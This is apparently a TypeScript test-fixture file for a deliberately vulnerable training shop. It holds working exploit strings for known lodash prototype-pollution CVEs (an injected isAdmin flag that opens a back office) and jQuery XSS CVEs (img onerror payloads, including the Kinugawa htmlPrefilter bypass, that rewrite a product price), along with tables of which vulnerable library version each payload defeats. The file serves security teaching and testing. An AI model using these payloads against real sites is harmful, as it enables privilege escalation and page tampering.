// The A06 lessons' payloads and what each mode does with them (F13): each lesson's stack test plays its own rows,
// and the Fixed matrix (a06-fixed-matrix.test.ts) imports the table instead of repeating it.
import type { Mode } from "../../packages/trace/src/types.ts";

/** lodash-pollution: the settings imports the lesson types into Account → Import settings. */
export const LODASH_PAYLOADS = {
  /** CVE-2018-3721: a `__proto__` key that `merge` follows onto Object.prototype (fixed in 4.17.5). */
  proto: '{"__proto__":{"isAdmin":true}}',
  /** CVE-2018-16487: `constructor.prototype`, which 4.17.5 to 4.17.10 still follow (fixed in 4.17.11). */
  constructor: '{"constructor":{"prototype":{"isAdmin":true}}}',
  /** The feature itself: a plain import every mode takes. */
  legit: '{"newsletter":false}',
} as const;

/** Whether an import of each payload opens the back office for a customer, by mode (the lodash each mode pins). */
export const LODASH_OPENS: Readonly<Record<Mode, { proto: boolean; constructor: boolean }>> = {
  vulnerable: { proto: true, constructor: true },
  naive: { proto: false, constructor: true },
  fixed: { proto: false, constructor: false },
};

/** The lodash each mode installs, as `third-party-notices.txt` names it and vulncheck reads it. */
export const LODASH_VERSIONS: Readonly<Record<Mode, string>> = { vulnerable: "4.17.4", naive: "4.17.10", fixed: "4.17.21" };

/** The back office's heading when it opens, and its refusal (no apostrophes, so a match never trips on one). */
export const LODASH_OFFICE = "Back office · Customers";
export const LODASH_REFUSED = "You do not have access to the back office.";

/** jquery-xss: the price every payload rewrites, and the text it writes there. */
export const JQUERY_PRICE = "1\u202F290 SEK"; // the shop writes thousands with a narrow no-break space
export const JQUERY_DEFACED = "Sold out: order at nordvik-outlet.example";

/** jquery-xss: the review deep link's id, the reviews the lesson posts, and the legitimate seeded review. */
export const JQUERY_PAYLOADS = {
  /**
   * CVE-2012-6708: a `?review=` id with a tag in it, which jQuery before 1.9.0 builds as HTML (a double-quoted
   * onerror, T1-C3). The lesson posts the same text as a plain review, which the server's allowlist refuses.
   */
  tag: `<img src=x onerror="document.querySelector('.price').textContent='${JQUERY_DEFACED}'">`,
  /** CVE-2020-11022: Masato Kinugawa's form, one allowed `img` whose `title` 3.4.1's htmlPrefilter cuts open. */
  kinugawa: `<img alt="<x" title="/><img src=x onerror='document.querySelector(\`.price\`).textContent=\`${JQUERY_DEFACED}\`'>">`,
  /** A seeded review in every mode: the little HTML reviews may use. */
  seeded: "<b>Warm and soft.</b> Bought two.",
} as const;

/** The lesson's deep link, relative to the mode's base. */
export const JQUERY_LINK = `products/wool-blanket?review=${JQUERY_PAYLOADS.tag}`;

/** Whether each payload rewrites the price for a visitor, by mode (the jQuery each mode serves). */
export const JQUERY_RUNS: Readonly<Record<Mode, { link: boolean; kinugawa: boolean }>> = {
  vulnerable: { link: true, kinugawa: false },
  naive: { link: false, kinugawa: true },
  fixed: { link: false, kinugawa: false },
};

/** The jQuery each mode serves, as its file name and banner say and vulncheck reads them. */
export const JQUERY_VERSIONS: Readonly<Record<Mode, string>> = { vulnerable: "1.8.3", naive: "3.4.1", fixed: "3.7.1" };

/** The CVEs vulncheck lists for each mode's jQuery (the snapshot's ranges). */
export const JQUERY_CVES: Readonly<Record<Mode, readonly string[]>> = {
  vulnerable: ["CVE-2012-6708", "CVE-2015-9251", "CVE-2019-11358", "CVE-2020-11022", "CVE-2020-11023"],
  naive: ["CVE-2020-11022", "CVE-2020-11023"],
  fixed: [],
};

/** The validator's refusal of the plain review. */
export const JQUERY_REFUSED = "Reviews may use bold, italics and pictures only.";
